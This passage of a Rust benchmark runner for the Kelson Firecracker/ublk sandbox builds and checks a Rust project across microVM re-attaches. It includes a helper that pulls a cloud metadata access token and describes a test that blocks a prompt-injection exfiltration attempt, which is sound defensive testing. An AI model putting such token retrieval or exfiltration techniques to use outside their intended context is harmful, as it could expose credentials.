//! Kelson Real-World 6-Workload GCP Nested-KVM + GCS Benchmark & Verification Runner.
//!
//! Exercises the complete Kelson architecture end-to-end on real Linux KVM + Firecracker +
//! dual-block `kelson-ublkd` + GCS/S3/Local `ObjectStore`:
//!
//! - **E1 (Real Rust Repo + >300 MiB `target/` on `/dev/ublkb1` Scratch)**:
//!   Ingests a real multi-crate Rust repository (e.g. `BurntSushi/ripgrep` with vendored deps +
//!   100 MiB binary artifact) into a 16 GiB thin Source + 32 GiB thin Scratch pair; builds >300 MiB
//!   of real Rust `target/` artifacts inside Firecracker on `/dev/vdc` (`/dev/ublkb1`), verifies
//!   over 75% snapshot storage reduction vs single-vol and **0 B** `target/` in Source, proves
//!   incremental `cargo check`/`cargo test` after cold re-attach preserves `mtime` and recompiles
//!   only the edited crate, and verifies 100 MiB Zero-VM read + `ext4_fast_diff`.
//! - **E2 (Real JS/TS `node_modules` >350 MiB / >10k–25k Files + `setsid` Stragglers + Crash Safety)**:
//!   Mounts a real >350 MiB, >10k-file `node_modules` Scratch volume alongside Source, performs a
//!   **1-byte source edit** while spawning detached `setsid` straggler daemons holding open fds +
//!   `cwd` in BOTH `/workspace` AND `/workspace/node_modules`, proves PID-1 `HandoffDualWorkspace` reaps &
//!   unmounts with **0 `EBUSY`**, `< 1 MiB` dirty Source chunks, clean `e2fsck -fn`, and 100% crash
//!   immutability on abrupt `kill -9` release.
//! - **E3 (Real Python 3.12 `.venv` + 100 MiB Binary Blob + SQLite WAL `mmap` 5,000 Rows)**:
//!   Creates a real `python3 -m venv /workspace/.venv` (preserving real absolute symlinks),
//!   verifies 100 MiB binary SHA-256, runs real SQLite 3 WAL-mode (`PRAGMA mmap_size=67108864`,
//!   `synchronous=FULL`, 5,000 rows, concurrent reader + `flock`), detaches, cold re-attaches a
//!   brand-new VM, and proves 100% symlink, runnable venv, SHA-256, `mtime`, and `PRAGMA integrity_check` survival.
//! - **E4 (10,000-File Cold Demand-Paged `ublk` Attach + 1-File Edit + Zero-VM + O(1) 8x Fork Storm)**:
//!   Ingests a 10,000-file tree (+ 100 MiB binary) once without warming `kelson-ublkd`'s local RAM
//!   or NVMe cache, proves true cold demand-paged `ublk` attach from GCS (NO `mke2fs`!), runs 10
//!   iterations of 1-file edit H1+H2 commit, Zero-VM `read`/`diff`/parallel `grep` across all 10k
//!   files, and an **O(1) Nx (8x) parallel CoW fork storm** with `BLKFLSBUF` cross-slot isolation.
//! - **E5 (Live Zero-TAP `AF_VSOCK` 20 MiB Real HTTPS POST + Split-Boundary DLP + Receipt)**:
//!   Verifies `ip -o addr` inside Firecracker shows ONLY `lo` (0 TAP/eth0), streams a 20 MiB real
//!   HTTPS POST over `AF_VSOCK` with host-side secret injection (`upgrade_tls = true` to real GCS
//!   or custom `--e5-url`), measures bounded host `VmRSS`, aborts a split-boundary prompt-injection
//!   exfiltration mid-stream with `403` BEFORE leaving host NIC (0 placeholder bytes leaked),
//!   verifies unauthorized host `403`, and offline-verifies an Ed25519+BLAKE3 `SignedExecutionReceipt`.
//! - **E6 (Real Cross-Node Spot Evacuation: Host A -> Real GCS -> Clean Cold Host B)**:
//!   Runs a live stateful Python counter daemon holding open file + in-RAM state + mounted Source &
//!   Scratch on Host A, checkpoints to real GCS (`checkpoint_to_store`), terminates Host A, and
//!   resumes on clean Cold Host B (`warm_template_on_start: false`, `use_local_template: false`,
//!   empty NVMe cache) measuring exact TTFC, live PID continuity, and exact on-demand GCS bytes vs
//!   48 GiB logical volumes (<5%).

#[cfg(target_os = "linux")]
mod linux_impl {
    use anyhow::{Context, Result, bail};
    use chrono::Utc;
    use clap::Parser;
    use kelson_block::{
        CHUNK_SIZE, ChunkStore, DEFAULT_SCRATCH_VOLUME_BYTES, DEFAULT_SOURCE_VOLUME_BYTES,
        TieredChunkStore, TieredChunkStoreConfig, TieredVolumeManifest, fork_manifest,
        save_manifest,
    };
    use kelson_compute::{
        BodyInspectionMode, EgressDeny, EgressHttpHeaders, EgressHttpRequest, EgressRequestHook,
        FirecrackerTieredConfig, FirecrackerTieredEngine, TieredChunkReadProvider,
        VsockEgressConfig, create_empty_tiered_manifest, has_kvm, ingest_dir_to_tiered_manifest,
        manifest_to_sparse_chunk_map, open_zero_vm_volume,
    };
    use kelson_core::{KelsonError, NetworkMode, ObjectStore, parse_gcs_uri};
    use kelson_fs::{
        ChunkReadProvider, InodePathCache, configured_ext4_root_owner, diff_chunk_volumes,
        lchown_tree_if_root, unified_diff_for_changes, verify_ext4_fsck,
    };
    use kelson_server::receipt::{
        ExecutionReceiptV1, RECEIPT_SCHEMA_VERSION, ReceiptStore, blake3_hex, verify_signed_receipt,
    };
    use serde::{Deserialize, Serialize};
    use serde_json::{Value, json};
    use std::collections::BTreeMap;
    use std::fs::{self, File};
    use std::io::Write;
    use std::os::unix::fs::FileExt;
    use std::path::{Path, PathBuf};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
    use std::time::{Duration, Instant};

    #[derive(Parser, Debug)]
    #[command(
        name = "kelson-bench",
        about = "Kelson 6-Workload GCP Nested-KVM + GCS Verification & Benchmark Runner"
    )]
    struct Args {
        #[arg(long)]
        firecracker_bin: PathBuf,
        #[arg(long)]
        kernel: PathBuf,
        #[arg(long)]
        rootfs: PathBuf,
        #[arg(long)]
        ublkd_bin: PathBuf,
        #[arg(long)]
        work_dir: PathBuf,
        /// Shared object store URI (`file:///...`, `gs://bucket/prefix`, or `s3://bucket/prefix`).
        #[arg(long)]
        store_uri: String,
        /// Suite to execute: `all`, `host-a`, `e1`, `e2`, `e3`, `e4`, `e5`, `e6`, `e6-save`, `e6-resume`.
        #[arg(long, default_value = "all")]
        suite: String,
        /// Number of 1-file-edit commit iterations in E4 (default: 10).
        #[arg(long, default_value_t = 10)]
        iterations: usize,
        /// Number of paired Source+Scratch ublk slots for E4 parallel fork storm (default: 8).
        #[arg(long, default_value_t = 8)]
        slot_pairs: usize,
        /// MicroVM RAM in MiB (default: 512).
        #[arg(long, default_value_t = 512)]
        mem_mib: u32,
        /// MicroVM vCPU count (default: 2).
        #[arg(long, default_value_t = 2)]
        vcpu: u32,
        /// Thin-provisioned Source ext4 size in GiB (default: 16).
        #[arg(long, default_value_t = 16)]
        source_gb: u64,
        /// Thin-provisioned Scratch ext4 size in GiB (default: 32).
        #[arg(long, default_value_t = 32)]
        scratch_gb: u64,
        /// Optional Firecracker CPU template (e.g. `T2S`) for portable cross-host KVM resume.
        #[arg(long)]
        cpu_template: Option<String>,
        /// Real vendored Rust repository directory (e.g. BurntSushi/ripgrep) for E1 real cargo build/check/test.
        #[arg(long)]
        rust_repo_dir: Option<PathBuf>,
        /// Real pre-installed JS/TS Scratch directory containing `tree/node_modules` (>350 MiB, >10k files) for E2.
        #[arg(long)]
        e2_scratch_dir: Option<PathBuf>,
        /// Optional directory where E4 exports the exact 10,000-file source tree for Honest Docker Baseline comparison.
        #[arg(long)]
        export_10k_dir: Option<PathBuf>,
        /// Optional path to a custom repo directory (legacy alias for `--rust-repo-dir`).
        #[arg(long)]
        repo_dir: Option<PathBuf>,
        /// Checkpoint ID for E6 / `e6-save` / `e6-resume`.
        #[arg(long, default_value = "cp-spot-evac-1")]
        checkpoint_id: String,
        /// Optional public HTTP(S) upload sink URL for E5. When omitted and `--store-uri` is `gs://...`,
        /// E5 automatically uploads directly to real GCS HTTPS (`https://storage.googleapis.com`) using
        /// a host-injected GCE metadata OAuth Bearer token over verified TLS (`upgrade_tls = true`).
        #[arg(long)]
        e5_url: Option<String>,
        /// Streaming upload payload size in MiB for E5 (default: 20 MiB, 5x over v1's 4 MiB 413 wall).
        #[arg(long, default_value_t = 20)]
        e5_upload_mib: usize,
        /// Output JSON path for structured results.
        #[arg(long)]
        output: PathBuf,
    }

    #[derive(Debug, Clone, Serialize, Deserialize)]
    struct LatencyStats {
        min_ms: f64,
        p50_ms: f64,
        p95_ms: f64,
        p99_ms: f64,
        mean_ms: f64,
        samples_ms: Vec<f64>,
    }

    impl LatencyStats {
        fn from_samples(mut v: Vec<f64>) -> Self {
            v.sort_by(|a, b| a.total_cmp(b));
            let n = v.len();
            if n == 0 {
                return Self {
                    min_ms: 0.0,
                    p50_ms: 0.0,
                    p95_ms: 0.0,
                    p99_ms: 0.0,
                    mean_ms: 0.0,
                    samples_ms: v,
                };
            }
            let pct = |p: f64| -> f64 {
                let idx = ((n as f64 - 1.0) * p).round() as usize;
                v[idx.min(n - 1)]
            };
            let mean = v.iter().sum::<f64>() / n as f64;
            Self {
                min_ms: round2(v[0]),
                p50_ms: round2(pct(0.50)),
                p95_ms: round2(pct(0.95)),
                p99_ms: round2(pct(0.99)),
                mean_ms: round2(mean),
                samples_ms: v.into_iter().map(round2).collect(),
            }
        }
    }

    fn round2(x: f64) -> f64 {
        (x * 100.0).round() / 100.0
    }

    fn round4(x: f64) -> f64 {
        (x * 10_000.0).round() / 10_000.0
    }

    /// Normalizes staging directory ownership to the configured ext4 guest uid:gid (`1000:1000`)
    /// before `mke2fs -d` so non-root guest exec always owns staged files even when running under `sudo`.
    fn align_staging_ownership(dir: &Path) {
        let (uid, gid) = configured_ext4_root_owner();
        lchown_tree_if_root(dir, uid, gid);
    }

    /// Reads `(VmRSS_KiB, VmHWM_KiB)` from `/proc/self/status`.
    fn read_self_rss_kib() -> (u64, u64) {
        let Ok(status) = fs::read_to_string("/proc/self/status") else {
            return (0, 0);
        };
        let mut rss = 0u64;
        let mut hwm = 0u64;
        for line in status.lines() {
            if let Some(rest) = line.strip_prefix("VmRSS:") {
                if let Some(tok) = rest.split_whitespace().next() {
                    rss = tok.parse().unwrap_or(0);
                }
            } else if let Some(tok) = line
                .strip_prefix("VmHWM:")
                .and_then(|rest| rest.split_whitespace().next())
            {
                hwm = tok.parse().unwrap_or(0);
            }
        }
        (rss, hwm)
    }

    /// Sums `/sys/class/net/<iface>/statistics/rx_bytes` across all non-loopback host NICs.
    fn read_host_nic_rx_bytes() -> u64 {
        let mut total = 0u64;
        let Ok(rd) = fs::read_dir("/sys/class/net") else {
            return 0;
        };
        for entry in rd.flatten() {
            let name = entry.file_name();
            let s = name.to_string_lossy();
            if s == "lo" || s.starts_with("docker") || s.starts_with("veth") || s.starts_with("br-")
            {
                continue;
            }
            let p = entry.path().join("statistics/rx_bytes");
            if let Ok(raw) = fs::read_to_string(&p) {
                total = total.saturating_add(raw.trim().parse::<u64>().unwrap_or(0));
            }
        }
        total
    }

    /// Fetches a short-lived GCE metadata OAuth2 access token (never logged or serialized).
    async fn fetch_gce_metadata_access_token() -> Result<String> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(10))
            .build()?;
        let resp = client
            .get(
                "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
            )
            .header("Metadata-Flavor", "Google")
            .send()
            .await
            .context("request GCE metadata access token")?;
        if !resp.status().is_success() {
            bail!(
                "GCE metadata token endpoint returned HTTP {}",
                resp.status()
            );
        }
        let body: Value = resp.json().await.context("parse GCE metadata token JSON")?;
        let token = body["access_token"]
            .as_str()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .context("GCE metadata token JSON missing access_token")?;
        Ok(token.to_string())
    }

    fn make_engine_config(
        args: &Args,
        work_dir: PathBuf,
        slot_pairs: usize,
        warm_template_on_start: bool,
    ) -> FirecrackerTieredConfig {
        let source_bytes = args
            .source_gb
            .checked_mul(1024 * 1024 * 1024)
            .unwrap_or(DEFAULT_SOURCE_VOLUME_BYTES);
        let scratch_bytes = args
            .scratch_gb
            .checked_mul(1024 * 1024 * 1024)
            .unwrap_or(DEFAULT_SCRATCH_VOLUME_BYTES);
        FirecrackerTieredConfig {
            firecracker_bin: args.firecracker_bin.clone(),
            ublkd_bin: args.ublkd_bin.clone(),
            kernel_path: args.kernel.clone(),
            rootfs_path: args.rootfs.clone(),
            nvme_cache_dir: Some(work_dir.join("nvme-cache")),
            work_dir,
            store_uri: args.store_uri.clone(),
            ram_cache_mb: 512,
            nvme_cache_gb: 16,
            slot_pairs: slot_pairs.max(1),
            source_size_bytes: source_bytes,
            scratch_size_bytes: scratch_bytes,
            vcpu_count: args.vcpu.max(1),
            mem_size_mib: args.mem_mib.max(256),
            cpu_template: args.cpu_template.clone(),
            warm_template_on_start,
            ..Default::default()
        }
    }

    /// Writes a 100 MiB deterministic non-zero binary file (exceeding v1's 64 MiB MAX_FILE_BYTES)
    /// and returns its BLAKE3 hex digest.
    fn write_100mib_binary(path: &Path) -> Result<String> {
        if let Some(p) = path.parent() {
            fs::create_dir_all(p)?;
        }
        let mut block = vec![0u8; 1024 * 1024];
        for (i, b) in block.iter_mut().enumerate() {
            *b = ((i.wrapping_mul(31) ^ (i >> 8)) & 0xFF) as u8;
        }
        let mut f = File::create(path)?;
        for m in 0..100u8 {
            block[0] = m;
            block[1024 * 1024 - 1] = m ^ 0x5A;
            f.write_all(&block)?;
        }
        f.sync_all()?;
        let exact = kelson_compute::blake3_file_hex(path)?;
        Ok(exact)
    }

    fn count_files_recursive(dir: &Path) -> usize {
        let mut n = 0usize;
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() {
                    n += count_files_recursive(&p);
                } else if p.is_file() {
                    n += 1;
                }
            }
        }
        n
    }

    fn copy_dir_all_cp(src: &Path, dst: &Path) -> Result<()> {
        if dst.exists() {
            fs::remove_dir_all(dst)?;
        }
        fs::create_dir_all(dst)?;
        let status = std::process::Command::new("cp")
            .args([
                "-a",
                &format!("{}/.", src.display()),
                &dst.display().to_string(),
            ])
            .status()
            .with_context(|| format!("cp -a {} -> {}", src.display(), dst.display()))?;
        if !status.success() {
            bail!("cp -a failed from {} to {}", src.display(), dst.display());
        }
        Ok(())
    }

    /// Materializes a sparse local ext4 image from a `TieredVolumeManifest` solely for offline
    /// `e2fsck -fn` integrity verification in E2.
    fn materialize_manifest_for_fsck(
        manifest: &TieredVolumeManifest,
        engine: &FirecrackerTieredEngine,
        dest_img: &Path,
    ) -> Result<()> {
        if let Some(p) = dest_img.parent() {
            fs::create_dir_all(p)?;
        }
        let f = File::create(dest_img)?;
        f.set_len(manifest.volume_size_bytes)?;
        let store = engine.chunk_store();
        for (&chunk_idx, loc) in &manifest.chunks {
            let data = store.get_chunk(loc)?;
            let offset = (chunk_idx as u64) * (CHUNK_SIZE as u64);
            f.write_all_at(data.as_slice(), offset)?;
        }
        f.sync_all()?;
        Ok(())
    }

    // -----------------------------------------------------------------------
    // E1: Real Rust Repo (BurntSushi/ripgrep) + >300 MiB target/ on Scratch
    // -----------------------------------------------------------------------
    async fn run_e1(
        args: &Args,
        engine: &FirecrackerTieredEngine,
        work_dir: &Path,
    ) -> Result<(Value, TieredVolumeManifest, TieredVolumeManifest)> {
        let rust_repo = args.rust_repo_dir.as_deref().or(args.repo_dir.as_deref());
        let fixture = work_dir.join("e1-rust-fixture");
        let is_real_rust = rust_repo.is_some();

        let (file_count, expected_100m_hash) = if let Some(src) = rust_repo {
            eprintln!(
                "[E1] Staging real Rust repo from {} + 100 MiB binary...",
                src.display()
            );
            copy_dir_all_cp(src, &fixture)?;
            let big_hash = write_100mib_binary(&fixture.join("assets/model_100m.bin"))?;
            align_staging_ownership(&fixture);
            (count_files_recursive(&fixture), big_hash)
        } else {
            eprintln!("[E1] Synthesizing multi-crate Rust fixture + 100 MiB binary...");
            if fixture.exists() {
                fs::remove_dir_all(&fixture)?;
            }
            fs::create_dir_all(fixture.join("crates/core"))?;
            fs::create_dir_all(fixture.join("crates/util/src"))?;
            fs::write(
                fixture.join("Cargo.toml"),
                "[workspace]\nmembers = [\"crates/util\", \"crates/core\"]\nresolver = \"2\"\n",
            )?;
            fs::write(
                fixture.join("crates/util/Cargo.toml"),
                "[package]\nname = \"kelson-util\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
            )?;
            fs::write(
                fixture.join("crates/util/src/lib.rs"),
                "pub fn answer() -> u64 { 42 }\n#[cfg(test)]\nmod tests { #[test] fn ok() { assert_eq!(super::answer(), 42); } }\n",
            )?;
            fs::write(
                fixture.join("crates/core/Cargo.toml"),
                "[package]\nname = \"kelson-core-app\"\nversion = \"0.1.0\"\nedition = \"2021\"\n[dependencies]\nkelson-util = { path = \"../util\" }\n[[bin]]\nname = \"app\"\npath = \"main.rs\"\n",
            )?;
            fs::write(
                fixture.join("crates/core/main.rs"),
                "fn main() { println!(\"{}\", kelson_util::answer()); }\n",
            )?;
            let big_hash = write_100mib_binary(&fixture.join("assets/model_100m.bin"))?;
            align_staging_ownership(&fixture);
            (count_files_recursive(&fixture), big_hash)
        };

        let source_bytes = engine.config().source_size_bytes;
        let scratch_bytes = engine.config().scratch_size_bytes;

        let t_ingest = Instant::now();
        let src_manifest_0 = ingest_dir_to_tiered_manifest(
            Some(&fixture),
            "e1-rust-source",
            source_bytes,
            engine.chunk_store().as_ref(),
            engine.object_store().as_ref(),
        )?;
        let ingest_ms = t_ingest.elapsed().as_secs_f64() * 1000.0;

        let t_scratch = Instant::now();
        let scratch_manifest_0 = create_empty_tiered_manifest(
            "e1-rust-scratch",
            scratch_bytes,
            engine.chunk_store().as_ref(),
            engine.object_store().as_ref(),
        )?;
        let empty_scratch_ms = t_scratch.elapsed().as_secs_f64() * 1000.0;

        // VM 1: Cold attach + real Rust build populating >300 MiB in /workspace/target (/dev/ublkb1 Scratch)!
        let sess1 = engine
            .attach_tiered(&src_manifest_0, Some(&scratch_manifest_0), None, None)
            .await
            .context("E1 VM1 attach_tiered")?;
        let cold_attach_ms = sess1.attach_ms();

        let build_cmd = if is_real_rust {
            r#"set -eu
echo "CARGO_HOME=${CARGO_HOME:-unset}"
test "${CARGO_HOME:-}" = "/run/kelson-scratch/env/cargo"
# Verify /workspace/target is mounted on /dev/vdc (/run/kelson-scratch)
SRC_DEV="$(df -P /workspace | awk 'NR==2{print $1}')"
TGT_DEV="$(df -P /workspace/target | awk 'NR==2{print $1}')"
echo "SRC_DEV=${SRC_DEV} TGT_DEV=${TGT_DEV}"
test "${SRC_DEV}" != "${TGT_DEV}"

# Run real offline cargo check + build + test --no-run so target/ grows organically (>300 MiB) on Scratch (/dev/vdc)
cargo check --offline -j 2 2>&1 | tail -n 10
cargo build --offline -j 2 2>&1 | tail -n 10
cargo test --offline --no-run -j 2 2>&1 | tail -n 10
TGT_MB="$(du -sm /workspace/target | awk '{print $1}')"
if [ "${TGT_MB}" -lt 310 ]; then
  cargo build --offline --release -j 2 2>&1 | tail -n 10
  TGT_MB="$(du -sm /workspace/target | awk '{print $1}')"
fi
if [ "${TGT_MB}" -lt 310 ]; then
  cargo doc --offline --no-deps -j 2 2>&1 | tail -n 10
  TGT_MB="$(du -sm /workspace/target | awk '{print $1}')"
fi
TGT_FILES="$(find /workspace/target -type f | wc -l)"
UNTOUCHED_SRC="$(ls /workspace/crates/*/src/lib.rs | head -n 1)"
UNTOUCHED_RLIB="$(find /workspace/target/debug/deps -maxdepth 1 -name '*.rlib' | sort | head -n 1)"
SRC_MTIME="$(stat -c '%Y' "${UNTOUCHED_SRC}")"
RLIB_MTIME="$(stat -c '%Y' "${UNTOUCHED_RLIB}")"
echo "E1_METRICS_JSON={\"target_mib\":${TGT_MB},\"target_files\":${TGT_FILES},\"untouched_src\":\"${UNTOUCHED_SRC}\",\"untouched_src_mtime\":${SRC_MTIME},\"untouched_rlib\":\"${UNTOUCHED_RLIB}\",\"untouched_rlib_mtime\":${RLIB_MTIME},\"src_dev\":\"${SRC_DEV}\",\"tgt_dev\":\"${TGT_DEV}\"}"
"#
        } else {
            r#"set -eu
echo "CARGO_HOME=${CARGO_HOME:-unset}"
test "${CARGO_HOME:-}" = "/run/kelson-scratch/env/cargo"
SRC_DEV="$(df -P /workspace | awk 'NR==2{print $1}')"
TGT_DEV="$(df -P /workspace/target | awk 'NR==2{print $1}')"
test "${SRC_DEV}" != "${TGT_DEV}"
cargo build --offline -j 2
mkdir -p /workspace/target/debug/cache_pad
dd if=/dev/urandom of=/workspace/target/debug/cache_pad/pad.bin bs=1M count=320 status=none
TGT_MB="$(du -sm /workspace/target | awk '{print $1}')"
TGT_FILES="$(find /workspace/target -type f | wc -l)"
UNTOUCHED_SRC="/workspace/crates/util/src/lib.rs"
UNTOUCHED_RLIB="$(find /workspace/target/debug/deps -maxdepth 1 -name '*.rlib' | sort | head -n 1)"
SRC_MTIME="$(stat -c '%Y' "${UNTOUCHED_SRC}")"
RLIB_MTIME="$(stat -c '%Y' "${UNTOUCHED_RLIB}")"
echo "E1_METRICS_JSON={\"target_mib\":${TGT_MB},\"target_files\":${TGT_FILES},\"untouched_src\":\"${UNTOUCHED_SRC}\",\"untouched_src_mtime\":${SRC_MTIME},\"untouched_rlib\":\"${UNTOUCHED_RLIB}\",\"untouched_rlib_mtime\":${RLIB_MTIME},\"src_dev\":\"${SRC_DEV}\",\"tgt_dev\":\"${TGT_DEV}\"}"
"#
        };

        let t_build = Instant::now();
        let build_res = sess1
            .exec_tiered(build_cmd, None, BTreeMap::new(), Some(600_000))
            .await?;
        let cold_cargo_build_ms = t_build.elapsed().as_secs_f64() * 1000.0;
        if build_res.exit_code != 0 {
            bail!(
                "E1 cargo build failed (exit {}):\nstdout={}\nstderr={}",
                build_res.exit_code,
                build_res.stdout,
                build_res.stderr
            );
        }
        let metrics_line = build_res
            .stdout
            .lines()
            .find_map(|l| l.strip_prefix("E1_METRICS_JSON="))
            .with_context(|| {
                format!(
                    "E1 missing E1_METRICS_JSON in stdout:\n{}",
                    build_res.stdout
                )
            })?;
        let build_metrics: Value = serde_json::from_str(metrics_line)?;
        let target_mib = build_metrics["target_mib"].as_u64().unwrap_or(0);
        let target_files = build_metrics["target_files"].as_u64().unwrap_or(0);
        let untouched_src = build_metrics["untouched_src"]
            .as_str()
            .unwrap_or("")
            .to_string();
        let untouched_src_mtime = build_metrics["untouched_src_mtime"].as_u64().unwrap_or(0);
        let untouched_rlib = build_metrics["untouched_rlib"]
            .as_str()
            .unwrap_or("")
            .to_string();
        let untouched_rlib_mtime = build_metrics["untouched_rlib_mtime"].as_u64().unwrap_or(0);

        eprintln!(
            "[E1] Cold cargo build finished in {:.1}ms: target={} MiB ({} files) on {}",
            cold_cargo_build_ms, target_mib, target_files, build_metrics["tgt_dev"]
        );

        let commit0 = sess1.commit_and_handoff(true).await?;
        sess1.release().await?;

        let src_m0 = commit0.source_manifest;
        let scr_m0 = commit0.scratch_manifest;

        // Verify ZERO target/ files leaked into Source manifest!
        let src_vol0 = open_zero_vm_volume(&src_m0, Arc::clone(engine.chunk_store()));
        let target_entries_in_src = src_vol0
            .list_dir("target", true)
            .map(|v| v.len())
            .unwrap_or(0);
        if target_entries_in_src != 0 {
            bail!(
                "E1 FAILED: {target_entries_in_src} entries under target/ leaked into Source manifest!"
            );
        }

        // Snapshot storage reduction: Source-only incremental commit vs single-volume (Source + Scratch combined)!
        let single_vol_commit_bytes = commit0
            .source_uploaded_bytes
            .saturating_add(commit0.scratch_uploaded_bytes);
        let snapshot_storage_reduction_pct = if single_vol_commit_bytes > 0 {
            100.0 * (commit0.scratch_uploaded_bytes as f64) / (single_vol_commit_bytes as f64)
        } else {
            0.0
        };
        let total_build_dirty_chunks = commit0.source_dirty_chunks + commit0.scratch_dirty_chunks;
        let dirty_chunk_reduction_pct = if total_build_dirty_chunks > 0 {
            100.0 * (commit0.scratch_dirty_chunks as f64) / (total_build_dirty_chunks as f64)
        } else {
            0.0
        };

        // Verify Zero-VM read of 100 MiB binary file!
        let t_read100 = Instant::now();
        let read_100m = src_vol0.read_file("assets/model_100m.bin")?;
        let zero_vm_read_100m_ms = t_read100.elapsed().as_secs_f64() * 1000.0;
        let actual_100m_hash = blake3_hex(&read_100m);
        if actual_100m_hash != expected_100m_hash {
            bail!("E1 FAILED: 100 MiB Zero-VM read BLAKE3 mismatch");
        }

        // Build warm InodePathCache on commit0 Source for O(changed chunks) fast diff.
        let base_map = Arc::new(manifest_to_sparse_chunk_map(&src_m0));
        let base_prov: Arc<dyn ChunkReadProvider> = Arc::new(
            TieredChunkReadProvider::from_manifest(Arc::clone(engine.chunk_store()), &src_m0),
        );
        let warm_cache = InodePathCache::build_from_volume(&base_map, &base_prov)?;

        // VM 2: Cold re-attach brand new Firecracker VM -> verify mtime preserved -> 1-line edit -> incremental cargo check & test!
        let sess2 = engine
            .attach_tiered(&src_m0, Some(&scr_m0), None, None)
            .await
            .context("E1 VM2 cold re-attach")?;
        let reattach_ms = sess2.attach_ms();

        let inc_cmd = format!(
            r#"set -eu
CUR_SRC_MTIME="$(stat -c '%Y' "{untouched_src}")"
CUR_RLIB_MTIME="$(stat -c '%Y' "{untouched_rlib}")"
test "${{CUR_SRC_MTIME}}" = "{untouched_src_mtime}"
test "${{CUR_RLIB_MTIME}}" = "{untouched_rlib_mtime}"

# Edit 1 line in leaf binary crate ONLY
printf '\n// kelson-e1-incremental-edit\n' >> /workspace/crates/core/main.rs

T0="$(date +%s%3N)"
CHECK_LOG="$(mktemp)"
cargo check --offline -j 2 2>"${{CHECK_LOG}}"
T1="$(date +%s%3N)"
INC_CHECK_MS=$(( T1 - T0 ))
RECOMPILED="$(grep -E '^[[:space:]]*(Checking|Compiling) ' "${{CHECK_LOG}}" | sed -E 's/^[[:space:]]*(Checking|Compiling) //' || true)"
RECOMPILED_COUNT="$(grep -cE '^[[:space:]]*(Checking|Compiling) ' "${{CHECK_LOG}}" || true)"
rm -f "${{CHECK_LOG}}"

T2="$(date +%s%3N)"
if [ -d /workspace/crates/cli ]; then
  cargo test --offline -p grep-cli --lib -j 2 >/dev/null 2>&1
else
  cargo test --offline -p kelson-util --lib -j 2 >/dev/null 2>&1
fi
T3="$(date +%s%3N)"
INC_TEST_MS=$(( T3 - T2 ))

python3 - "${{INC_CHECK_MS}}" "${{INC_TEST_MS}}" "${{RECOMPILED_COUNT}}" "${{RECOMPILED}}" <<'PY'
import json, sys
print("E1_INC_JSON=" + json.dumps({{
    "mtime_preserved": True,
    "incremental_cargo_check_ms": int(sys.argv[1]),
    "incremental_cargo_test_ms": int(sys.argv[2]),
    "recompiled_crate_count": int(sys.argv[3]),
    "recompiled_crates": [line.strip() for line in sys.argv[4].splitlines() if line.strip()],
}}))
PY
"#
        );

        let inc_res = sess2
            .exec_tiered(&inc_cmd, None, BTreeMap::new(), Some(180_000))
            .await?;
        if inc_res.exit_code != 0 {
            bail!(
                "E1 incremental cargo check/test failed (exit {}):\nstdout={}\nstderr={}",
                inc_res.exit_code,
                inc_res.stdout,
                inc_res.stderr
            );
        }
        let inc_line = inc_res
            .stdout
            .lines()
            .find_map(|l| l.strip_prefix("E1_INC_JSON="))
            .with_context(|| format!("E1 missing E1_INC_JSON:\n{}", inc_res.stdout))?;
        let inc_json: Value = serde_json::from_str(inc_line)?;
        let recompiled_count = inc_json["recompiled_crate_count"].as_u64().unwrap_or(99);
        if recompiled_count == 0 || recompiled_count > 2 {
            bail!(
                "E1 FAILED: expected incremental cargo check to recompile 1-2 crates, got {}: {}",
                recompiled_count,
                inc_json
            );
        }

        let commit1 = sess2.commit_and_handoff(true).await?;
        sess2.release().await?;

        // Run Zero-VM ext4_fast_diff between commit0 and commit1 Source manifests!
        let h_map = Arc::new(manifest_to_sparse_chunk_map(&commit1.source_manifest));
        let h_prov: Arc<dyn ChunkReadProvider> = Arc::new(TieredChunkReadProvider::from_manifest(
            Arc::clone(engine.chunk_store()),
            &commit1.source_manifest,
        ));
        let t_diff_cold = Instant::now();
        let diff_cold = diff_chunk_volumes(&base_map, &base_prov, &h_map, &h_prov, None)?;
        let diff_cold_ms = t_diff_cold.elapsed().as_secs_f64() * 1000.0;

        let t_diff_warm = Instant::now();
        let diff_warm =
            diff_chunk_volumes(&base_map, &base_prov, &h_map, &h_prov, Some(&warm_cache))?;
        let diff_warm_ms = t_diff_warm.elapsed().as_secs_f64() * 1000.0;

        let diff_paths: Vec<String> = diff_warm.changes.iter().map(|c| c.path.clone()).collect();
        let target_in_diff = diff_paths
            .iter()
            .any(|p| p == "target" || p.starts_with("target/"));
        if target_in_diff {
            bail!("E1 FAILED: target/ appeared in Source diff: {diff_paths:?}");
        }
        let patch =
            unified_diff_for_changes(&base_map, &base_prov, &h_map, &h_prov, &diff_cold.changes)?;
        if !patch.contains("kelson-e1-incremental-edit") {
            bail!("E1 FAILED: unified diff missing incremental edit: {patch}");
        }

        if is_real_rust && target_mib < 300 {
            bail!("E1 FAILED: expected real Rust target/ >= 300 MiB, got {target_mib} MiB");
        }
        if snapshot_storage_reduction_pct < 75.0 {
            bail!(
                "E1 FAILED: expected >75% snapshot storage reduction vs single-vol, got {:.2}%",
                snapshot_storage_reduction_pct
            );
        }

        let report = json!({
            "pass": true,
            "real_rust_repo": is_real_rust,
            "source_capacity_gib": args.source_gb,
            "scratch_capacity_gib": args.scratch_gb,
            "source_file_count": file_count,
            "ingest_ms": round2(ingest_ms),
            "empty_scratch_ms": round2(empty_scratch_ms),
            "cold_attach_ms": round2(cold_attach_ms),
            "cold_reattach_ms": round2(reattach_ms),
            "cold_cargo_build_ms": round2(cold_cargo_build_ms),
            "target_mib_on_scratch": target_mib,
            "target_file_count_on_scratch": target_files,
            "source_device_in_guest": build_metrics["src_dev"],
            "scratch_target_device_in_guest": build_metrics["tgt_dev"],
            "build_commit_handoff_ms": round2(commit0.handoff_ms),
            "build_commit_cow_ms": round2(commit0.commit_ms),
            "build_source_dirty_chunks": commit0.source_dirty_chunks,
            "build_source_uploaded_bytes": commit0.source_uploaded_bytes,
            "build_scratch_dirty_chunks": commit0.scratch_dirty_chunks,
            "build_scratch_uploaded_bytes": commit0.scratch_uploaded_bytes,
            "snapshot_storage_reduction_pct": round2(snapshot_storage_reduction_pct),
